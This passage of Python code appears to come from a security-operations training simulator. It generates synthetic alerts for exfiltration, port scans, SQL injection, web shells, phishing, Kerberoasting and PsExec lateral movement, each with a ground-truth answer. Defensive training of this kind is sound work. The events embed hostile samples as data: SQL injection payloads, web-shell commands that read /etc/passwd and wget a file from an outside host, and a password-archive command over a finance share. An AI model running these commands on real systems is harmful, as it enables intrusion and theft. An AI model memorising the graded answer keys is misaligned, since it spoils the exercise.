                 "why": f"Hundreds of TXT queries with 40+ character encoded labels to a 2-day-old domain ({fd}) - data being smuggled out over DNS.",
                 "clue": "qtype=TXT, Base32-looking labels, brand-new domain, hundreds of unique names."}
    return _res(rule="DNS Tunneling Suspected", title=f"Long random DNS queries from {host}", host=host, user=u, src=hip(host), dest=fd, events=ev,
                truth=truth, facts={"domain": fd, "queries": len(ev), "host": host}, playbook="pb_dns", entities=[host, fd], intel=[fd])


def exfil(rng, t, variant, subtle):
    t0 = t - rnd(rng, 1200, 3000)
    if variant == "benign":
        ev = [ev_fw(t0 + i * 300, "allowed", hip("BKP01"), "192.0.2.200", 443, bytes_out=int(rnd(rng, 3e8, 6e8)), bytes_in=40000, rule="allow-backup-offsite") for i in range(4)]
        truth = {"disposition": "btp", "severity": "low",
                 "why": "BKP01 sending to 192.0.2.200 is the contracted off-site backup provider - this happens every night.",
                 "clue": "Source BKP01, destination in intel as the backup provider, firewall rule allow-backup-offsite."}
        return _res(rule="Large Outbound Transfer", title="Large outbound transfer from BKP01", host="BKP01", user="svc_backup", src=hip("BKP01"),
                    dest="192.0.2.200", events=ev, truth=truth, facts={"bytes": sum(e["bytes_out"] for e in ev)}, playbook="pb_exfil",
                    entities=["BKP01", "192.0.2.200"])
    u = _u(rng, [x for x in USERS if USERS[x]["dept"] in ("Finance", "Sales", "Accounting", "Legal")])
    host = USERS[u]["host"]
    dest = internet_ip(rng)
    dom = rng.choice(["anonfiles-share.example", "quickupload.example", "file-drop.example"])
    ev = [ev_edr(t0 - 300, host, u, "7z.exe", "cmd.exe", f"7z.exe a -pK3str3l C:\\Users\\Public\\q4.7z \\\\FS01\\Finance\\*", signed=True),
          ev_dns(t0 - 20, host, dom, answer=dest)]
    total = 0
    for i in range(int(rnd(rng, 5, 9))):
        b = int(rnd(rng, 6e7, 1.4e8))
        total += b
        ev.append(ev_proxy(t0 + i * 90, host, u, f"https://{dom}/upload", b, 900, "File Sharing", method="POST"))
        ev.append(ev_fw(t0 + i * 90, "allowed", hip(host), dest, 443, bytes_out=b, bytes_in=1200))
    truth = {"disposition": "tp_escalate", "severity": "critical",
             "why": f"{u} zipped the Finance share with a password (7z -p) and uploaded ~{total // 1_000_000} MB to an anonymous file-sharing site. Data theft.",
             "clue": "7z with a password reading \\\\FS01\\Finance, then large POSTs to a file-sharing site that isn't used by the company."}
    return _res(rule="Large Outbound Transfer", title=f"Large outbound transfer from {host}", host=host, user=u, src=hip(host), dest=dest, events=ev,
                truth=truth, facts={"bytes": total, "mb": total // 1_000_000, "domain": dom, "user": u, "host": host}, playbook="pb_exfil",
                entities=[host, u, dom, dest])


def port_scan(rng, t, variant, subtle):
    t0 = t - rnd(rng, 600, 1200)
    ports = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 1433, 3306, 3389, 5432, 5900, 5985, 8080, 8443]
    if variant == "external":
        src = internet_ip(rng)
        ev = [ev_fw(t0 + i * 1.5, "blocked", src, "10.10.1.10", p) for i, p in enumerate(ports)]
        truth = {"disposition": "tp_tier1", "severity": "low",
                 "why": f"An internet host ({src}) scanned WEB01 and the firewall BLOCKED every port. Background noise - document and move on (block if it persists).",
                 "clue": "Every line action=blocked, source on the internet."}
        return _res(rule="Port Scan Detected", title=f"Port scan from {src}", host="FW01", user="", src=src, events=ev, truth=truth,
                    facts={"src": src, "ports": len(ports), "allowed": 0}, playbook="pb_scan", entities=[src])
    if variant == "scanner":
        src = hip("VULN01")
        calx = [cal(t0 - 3600, "Security (rcole)", "Weekly authorised vulnerability scan from VULN01 tonight")]
        ev = [ev_fw(t0 + i * 1.2, "allowed", src, hip(rng.choice(["DC01", "FS01", "APP01", "DB01"])), p) for i, p in enumerate(ports)]
        truth = {"disposition": "btp", "severity": "low",
                 "why": "VULN01 is the authorised vulnerability scanner and tonight's scan is on the calendar.",
                 "clue": "Source 10.10.5.20 = VULN01, calendar entry."}
        return _res(rule="Port Scan Detected", title="Port scan from 10.10.5.20", host="FW01", user="", src=src, events=ev, truth=truth,
                    calendar=calx, facts={"src": src}, playbook="pb_scan", entities=["VULN01"])
    u = _u(rng, USERS)
    host = USERS[u]["host"]
    src = hip(host)
    targets = ["DC01", "FS01", "APP01", "DB01", "BKP01"]
    ev = [ev_fw(t0 + i * 0.7, "allowed" if p in (445, 3389, 135) else "blocked", src, hip(rng.choice(targets)), p) for i, p in enumerate(ports * 2)]
    truth = {"disposition": "tp_escalate", "severity": "high",
             "why": f"A normal user's workstation ({host}) is scanning servers - workstations don't do that. It's likely compromised and the attacker is mapping the network.",
             "clue": f"Source {src} is {host} (a workstation, not the scanner); no scan on the calendar."}
    return _res(rule="Port Scan Detected", title=f"Port scan from {src}", host="FW01", user=u, src=src, events=ev, truth=truth,
                facts={"src": src, "host": host}, playbook="pb_scan", entities=[host])


def sqli(rng, t, variant, subtle):
    ip = _ip(rng)
    t0 = t - rnd(rng, 600, 1500)
    ua = rng.choice(["sqlmap/1.8.2#stable (https://sqlmap.org)", W.UA_NORMAL[3]])
    payloads = ["/track?id=1%27%20OR%20%271%27=%271", "/track?id=1%20UNION%20SELECT%20NULL,NULL--", "/track?id=1%20UNION%20SELECT%20username,password%20FROM%20users--",
                "/track?id=1%27%20AND%20SLEEP(5)--", "/track?id=-1%20UNION%20SELECT%20table_name,2%20FROM%20information_schema.tables--"]
    ev = []
    for i in range(int(rnd(rng, 20, 50))):
        ev.append(ev_web(t0 + i * rnd(rng, 2, 6), ip, "GET", rng.choice(payloads), rng.choice([403, 403, 404, 500]), rng.randint(150, 600), ua))
    if variant == "success":
        ev.append(ev_web(ev[-1]["_time"] + 5, ip, "GET", payloads[2], 200, int(rnd(rng, 180000, 420000)), ua))
        truth = {"disposition": "tp_escalate", "severity": "critical",
                 "why": f"One UNION SELECT username,password request got a 200 with a huge response - the database returned the users table to {ip}.",
                 "clue": "status=200 with bytes in the hundreds of thousands on a UNION SELECT request (normal tracking pages are a few KB)."}
    else:
        truth = {"disposition": "tp_tier1", "severity": "medium",
                 "why": f"SQL injection attempts from {ip}, but every one was refused (403/404/500) with tiny responses. Block the IP and tell the web team.",
                 "clue": "No 200 responses to any payload."}
    return _res(rule="Web Attack - SQL Injection", title=f"SQL injection against WEB01 from {ip}", host="WEB01", user="", src=ip, events=ev, truth=truth,
                facts={"attacker_ip": ip, "requests": len(ev), "success": variant == "success"}, playbook="pb_web", entities=[ip, "WEB01"])


def web_shell(rng, t, variant, subtle):
    ip = _ip(rng)
    t0 = t - rnd(rng, 900, 1800)
    shell = f"/uploads/{rand_label(rng, 6)}.php"
    ev = [ev_web(t0, ip, "POST", "/upload", 200, 512, W.UA_NORMAL[0])]
    cmds = ["whoami", "id", "uname%20-a", "cat%20/etc/passwd", "ls%20-la%20/var/www", "wget%20http://198.51.100.23/x%20-O%20/tmp/x"]
    for i, c in enumerate(cmds):
        ev.append(ev_web(t0 + 60 + i * rnd(rng, 20, 50), ip, "GET", f"{shell}?cmd={c}", 200, rng.randint(80, 2400), W.UA_NORMAL[0]))
    ev.append(ev_fw(ev[-1]["_time"] + 2, "allowed", hip("WEB01"), "198.51.100.23", 80, bytes_out=300, bytes_in=48000))
    truth = {"disposition": "tp_escalate", "severity": "critical",
             "why": f"{ip} uploaded {shell} and is running commands through it (whoami, cat /etc/passwd, wget...). WEB01 then downloaded a file from a known C2 server.",
             "clue": "?cmd= requests to a .php in /uploads all returning 200, then WEB01 connecting out to 198.51.100.23."}
    return _res(rule="Possible Web Shell", title=f"Possible web shell {shell} on WEB01", host="WEB01", user="", src=ip, events=ev, truth=truth,
                facts={"attacker_ip": ip, "shell": shell, "commands": len(cmds)}, playbook="pb_web", entities=[ip, "WEB01", "198.51.100.23"])


def rdp_inbound(rng, t, variant, subtle):
    ip = _ip(rng)
    t0 = t - rnd(rng, 600, 1500)
    if variant == "blocked":
        ev = [ev_fw(t0 + i * 3, "blocked", ip, W.OFFICE_IP, 3389) for i in range(30)]
        truth = {"disposition": "fp", "severity": "low",
                 "why": "Every connection was BLOCKED - the rule should only fire on allowed traffic. Internet RDP scanning is constant; tune the rule.",
                 "clue": "action=blocked on every line (the rule logic says action=allowed)."}
        facts = {"src": ip, "allowed": False}
    else:
        host = rng.choice(["APP01", "FS01"])
        ev = [ev_fw(t0 + i * 4, "allowed", ip, hip(host), 3389, bytes_out=rng.randint(800, 4000), bytes_in=rng.randint(900, 6000), rule="TEMP-vendor-rdp") for i in range(25)]
        ev += [ev_win(t0 + i * 4 + 1, 4625, host, rng.choice(["administrator", "admin", "jsmith"]), src_ip=ip, logon_type=10, status="0xC000006A") for i in range(20)]
        truth = {"disposition": "tp_escalate", "severity": "high",
                 "why": f"A temporary firewall rule (TEMP-vendor-rdp) exposes {host}'s RDP to the internet and {ip} is already guessing passwords. Close the exposure now.",
                 "clue": "action=allowed with rule=TEMP-vendor-rdp, followed by 4625 type-10 failures from the same IP."}
        facts = {"src": ip, "allowed": True, "host": host, "rule": "TEMP-vendor-rdp"}
    return _res(rule="Inbound RDP From Internet", title=f"Inbound RDP from {ip}", host="FW01", user="", src=ip, events=ev, truth=truth,
                facts=facts, playbook="pb_scan", entities=[ip])


def phishing(rng, t, variant, subtle):
    t0 = t - rnd(rng, 1200, 2400)
    victims = rng.sample(list(USERS), rng.randint(3, 6))
    if variant == "marketing":
        ev = [ev_mail(t0 + i * 2, "newsletter@freightweekly.example", f"{v}@{W.DOMAIN}", "Weekly freight news", spf="pass", dkim="pass", dmarc="fail",
                      url="https://freightweekly.example/news") for i, v in enumerate(victims)]
        truth = {"disposition": "fp", "severity": "low",
                 "why": "A newsletter the company subscribes to, with a DMARC misconfiguration on the sender's side. Link goes to the real site. Not phishing.",
                 "clue": "Known sender used by many staff, real site link, SPF/DKIM pass."}
        return _res(rule="Suspicious Email Delivered", title="Email failed DMARC: Weekly freight news", host="MAIL01", user="", src="newsletter@freightweekly.example",
                    events=ev, truth=truth, facts={"recipients": len(victims), "clicked": []}, playbook="pb_phish", entities=["freightweekly.example"])
    dom = rng.choice(["kestre1logistics-sso.example", "micros0ft-login.example", "kestrel-payroll.example"])
    url = f"https://{dom}/login?session={rand_label(rng, 10)}"
    W.intel_add(dom, "domain", "malicious", "Credential-phishing page imitating Microsoft 365 sign-in")
    sender = rng.choice(["it-support@kestrellogistics-help.example", "payroll@kestrel-payroll.example"])
    ev = [ev_mail(t0 + i * 2, sender, f"{v}@{W.DOMAIN}", rng.choice(["Action required: password expires today", "Your payslip is ready"]),
                  spf="fail", dkim="none", dmarc="fail", url=url, reply_to="collect@" + dom) for i, v in enumerate(victims)]
    clicked = []
    if variant == "clicked":
        v = rng.choice(victims)
        clicked = [v]
        ev.append(ev_dns(t0 + 600, USERS[v]["host"], dom, answer=internet_ip(rng)))
        ev.append(ev_proxy(t0 + 602, USERS[v]["host"], v, url, 900, 14000, "Uncategorized"))
        ev.append(ev_proxy(t0 + 650, USERS[v]["host"], v, f"https://{dom}/login", 2400, 1100, "Uncategorized", method="POST"))
        truth = {"disposition": "tp_escalate", "severity": "high",
                 "why": f"Credential phishing reached {len(victims)} mailboxes and {v} clicked AND submitted the form (POST) - assume their password is stolen.",
                 "clue": f"Proxy shows {v} visiting the link and a POST to the fake login page."}
    else:
        truth = {"disposition": "tp_tier1", "severity": "medium",
                 "why": f"Real credential phishing to {len(victims)} users, but nobody visited the link. Purge the emails, block the domain and sender, close.",
                 "clue": "No proxy or DNS hits for the phishing domain."}
    return _res(rule="Phishing Link Clicked" if variant == "clicked" else "Suspicious Email Delivered",
                title=f"Phishing: '{ev[0]['subject']}'", host="MAIL01", user=clicked[0] if clicked else "", src=sender, dest=dom, events=ev, truth=truth,
                facts={"domain": dom, "sender": sender, "recipients": len(victims), "clicked": clicked}, playbook="pb_phish", entities=[dom, sender], intel=[dom])


def kerberoast(rng, t, variant, subtle):
    t0 = t - rnd(rng, 600, 1200)
    if variant == "benign":
        ev = [ev_win(t0 + i * 600, 4769, "DC01", "svc_sccm", service_name="LEGACYAPP$", ticket_encryption="0x17", src_ip=hip("APP01")) for i in range(4)]
        truth = {"disposition": "fp", "severity": "low",
                 "why": "One legacy service asking for the same single service ticket with RC4 on a schedule - an old app that only supports RC4. Tune it out (and plan to fix the app).",
                 "clue": "Same one service name, from a server, at regular intervals - not many different services."}
        return _res(rule="Kerberoasting", title="RC4 Kerberos tickets requested", host="DC01", user="svc_sccm", src=hip("APP01"), events=ev, truth=truth,
                    facts={"services": 1}, playbook="pb_new_admin", entities=["svc_sccm"])
    u = _u(rng, [x for x in USERS if not USERS[x].get("admin")])
    host = USERS[u]["host"]
    svcs = ["MSSQLSvc/DB01", "HTTP/APP01", "svc_backup", "svc_web", "svc_scan", "CIFS/FS01", "svc_sccm"]
    ev = [ev_win(t0 + i * 2, 4769, "DC01", u, service_name=s, ticket_encryption="0x17", src_ip=hip(host)) for i, s in enumerate(svcs)]
    truth = {"disposition": "tp_escalate", "severity": "high",
             "why": f"{u}'s session asked for RC4 tickets for {len(svcs)} different service accounts in seconds - Kerberoasting, to crack service passwords offline.",
             "clue": "Many different service_name values, encryption 0x17 (RC4), in a burst, from a workstation."}
    return _res(rule="Kerberoasting", title=f"Kerberoasting from {host}", host="DC01", user=u, src=hip(host), events=ev, truth=truth,
                facts={"user": u, "services": len(svcs), "host": host}, playbook="pb_new_admin", entities=[u, host])


def usb(rng, t, variant, subtle):
    u = _u(rng, USERS)
    host = USERS[u]["host"]
    t0 = t - rnd(rng, 600, 1800)
    n = rng.randint(400, 1800)
    ev = [ev_edr(t0, host, u, "explorer.exe", "userinit.exe", f"copy {n} files to E:\\ (USB mass storage, 'SanDisk Ultra')",
                 action="allowed", signature="Removable media: mass file copy")]
    if variant == "benign":
        calx = [cal(t0 - 3600, "IT (hrivera)", f"Approved: {USERS[u]['name']} copies marketing assets to an encrypted company USB for the trade show")]
        truth = {"disposition": "btp", "severity": "low", "why": "Approved, documented copy to a company-issued encrypted USB.",
                 "clue": "Calendar entry naming the user and the reason."}
        return _res(rule="Mass Copy To Removable Media", title=f"Mass copy to USB on {host}", host=host, user=u, src="", events=ev, truth=truth,
                    calendar=calx, facts={"user": u, "files": n}, playbook="pb_insider", entities=[host, u])
    ev.insert(0, ev_edr(t0 - 120, host, u, "explorer.exe", "userinit.exe", "browse \\\\FS01\\HR\\Salaries and \\\\FS01\\Legal\\Contracts"))
    calx = [cal(t0 - 86400 * 2, "HR (ewalsh)", f"{USERS[u]['name']} resigned - last day Friday")]
    truth = {"disposition": "tp_escalate", "severity": "high",
             "why": f"{USERS[u]['name']} resigned two days ago and is copying HR salary and legal files to a personal USB. Escalate quietly - insider case for IR/HR.",
             "clue": "Resignation on the calendar; files from HR/Legal shares that aren't their job; no approval."}
    return _res(rule="Mass Copy To Removable Media", title=f"Mass copy to USB on {host}", host=host, user=u, src="", events=ev, truth=truth,
                calendar=calx, facts={"user": u, "files": n}, playbook="pb_insider", entities=[host, u])


def psexec(rng, t, variant, subtle):
    t0 = t - rnd(rng, 600, 1500)
    targets = rng.sample(["FS01", "APP01", "BKP01", "WS02", "WS03", "WS10", "WS11"], 4)
    if variant == "benign":
        ev = [ev_win(t0 + i * 40, 7045, h, "jsmith", service_name="PSEXESVC", image_path="%SystemRoot%\\PSEXESVC.exe", src_ip=hip("WS05")) for i, h in enumerate(targets)]
        calx = [cal(t0 - 3600, "IT (jsmith)", "Emergency patch: jsmith pushes KB5039 with PsExec to hosts the SCCM agent is broken on")]
        truth = {"disposition": "btp", "severity": "low",
                 "why": "jsmith (sysadmin) used PsExec from WS05 under an emergency patch change. Admin tool, admin account, admin workstation, documented.",
                 "clue": "Source WS05, user jsmith, matching change entry."}
        return _res(rule="Remote Service Creation (PsExec-like)", title="PSEXESVC installed on 4 hosts", host=targets[0], user="jsmith", src=hip("WS05"),
                    events=ev, truth=truth, calendar=calx, facts={"hosts": len(targets)}, playbook="pb_malware", entities=["jsmith", "WS05"])
    u = _u(rng, [x for x in USERS if not USERS[x].get("admin")])
    src_host = USERS[u]["host"]
    ev = [ev_win(t0 + i * 25, 7045, h, "svc_backup", service_name="PSEXESVC", image_path="%SystemRoot%\\PSEXESVC.exe", src_ip=hip(src_host)) for i, h in enumerate(targets)]
    ev += [ev_edr(t0 + i * 25 + 3, h, "SYSTEM", "cmd.exe", "PSEXESVC.exe", "cmd.exe /c whoami & net group \"Domain Admins\" /domain") for i, h in enumerate(targets) if h.startswith("WS")]
    truth = {"disposition": "tp_escalate", "severity": "critical",
             "why": f"The BACKUP service account is being used from {u}'s workstation ({src_host}) to install PsExec on {len(targets)} hosts and run recon. Stolen credentials + lateral movement.",
             "clue": "svc_backup should only ever run on BKP01; source is a normal user's workstation; recon commands follow."}
    return _res(rule="Remote Service Creation (PsExec-like)", title=f"PSEXESVC installed on {len(targets)} hosts", host=targets[0], user="svc_backup",
                src=hip(src_host), events=ev, truth=truth, facts={"hosts": len(targets), "src_host": src_host}, playbook="pb_malware",
                entities=["svc_backup", src_host])


# ================================================================== registry
SCENARIOS = {
    # name: (builder, variants with weights, difficulty 1-5 (how hard it is to tell), category)
    "ssh_brute":   (ssh_brute, {"fail": 3, "success": 1}, 1, "Identity"),
    "lockout":     (lockout, {"benign": 3, "malicious": 1}, 1, "Identity"),
    "port_scan":   (port_scan, {"external": 2, "scanner": 2, "internal": 1}, 1, "Network"),
    "malware":     (malware, {"blocked": 2, "ran": 1}, 2, "Endpoint"),
    "phishing":    (phishing, {"marketing": 1, "unclicked": 2, "clicked": 1}, 2, "Email"),
    "sqli":        (sqli, {"fail": 2, "success": 1}, 2, "Web"),
    "spray":       (spray, {"fail": 2, "success": 1}, 2, "Identity"),
    "rdp_inbound": (rdp_inbound, {"blocked": 2, "allowed": 1}, 2, "Network"),
    "travel":      (travel, {"benign": 2, "malicious": 1}, 3, "Identity"),
    "mfa_spam":    (mfa_spam, {"benign": 1, "malicious": 1}, 3, "Identity"),
    "enc_ps":      (enc_ps, {"benign": 1, "malicious": 1}, 3, "Endpoint"),
    "sched_task":  (sched_task, {"benign": 1, "malicious": 1}, 3, "Endpoint"),
    "defender_off": (defender_off, {"benign": 1, "malicious": 1}, 3, "Endpoint"),
    "new_admin":   (new_admin, {"benign": 1, "malicious": 1}, 3, "Identity"),
    "beacon":      (beacon, {"benign": 1, "malicious": 1}, 4, "Network"),
    "dns_tunnel":  (dns_tunnel, {"benign": 1, "malicious": 1}, 4, "Network"),
    "exfil":       (exfil, {"benign": 1, "malicious": 1}, 4, "Data"),
    "log_cleared": (log_cleared, {"benign": 1, "malicious": 1}, 4, "Endpoint"),
    "usb":         (usb, {"benign": 1, "malicious": 1}, 4, "Data"),
    "web_shell":   (web_shell, {"malicious": 1}, 4, "Web"),
    "kerberoast":  (kerberoast, {"benign": 1, "malicious": 1}, 5, "Identity"),
    "psexec":      (psexec, {"benign": 1, "malicious": 1}, 5, "Endpoint"),
}


def build(name, rng, t, variant=None, subtle=0, force=None):
    fn, variants, diff, cat = SCENARIOS[name]
    FORCE.clear()
    FORCE.update(force or {})
    if variant is None:
        keys = list(variants)
        variant = rng.choices(keys, weights=[variants[k] for k in keys])[0]
    W.CURRENT = {}
    try:
        r = fn(rng, t, variant, subtle)
        r["intel_entries"] = W.CURRENT
    finally:
        W.CURRENT = None
        FORCE.clear()
    late = max(e["_time"] for e in r["events"]) - (t - 5)
    if late > 0:                               # keep every event in the past
        for e in r["events"]:
            e["_time"] -= late
            e["_raw"] = e["_raw"]              # raw text keeps its own stamp; refreshed below
        for c in r["calendar"]:
            c["time"] -= late
        for k in ("first", "last"):
            if k in r["facts"]:
                r["facts"][k] -= late
        _restamp(r["events"])
    r["first_time"] = r["events"][0]["_time"]
    r["last_time"] = r["events"][-1]["_time"]
    r.update(scenario=name, variant=variant, difficulty=diff, category=cat)
    return r


def _restamp(events):
    """After shifting times, rewrite the timestamp inside each raw line so _raw and _time agree."""
    import re
    for e in events:
        t = e["_time"]
        raw = e["_raw"]
        raw = re.sub(r"\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z", W.ts(t), raw, count=1)
        raw = re.sub(r"\[\d{2}/\w{3}/\d{4}:\d{2}:\d{2}:\d{2} \+0000\]", "[" + W.ts(t, "apache") + "]", raw, count=1)
        raw = re.sub(r"^\w{3} \d{2} \d{2}:\d{2}:\d{2}", W.ts(t, "syslog"), raw, count=1)
        e["_raw"] = raw
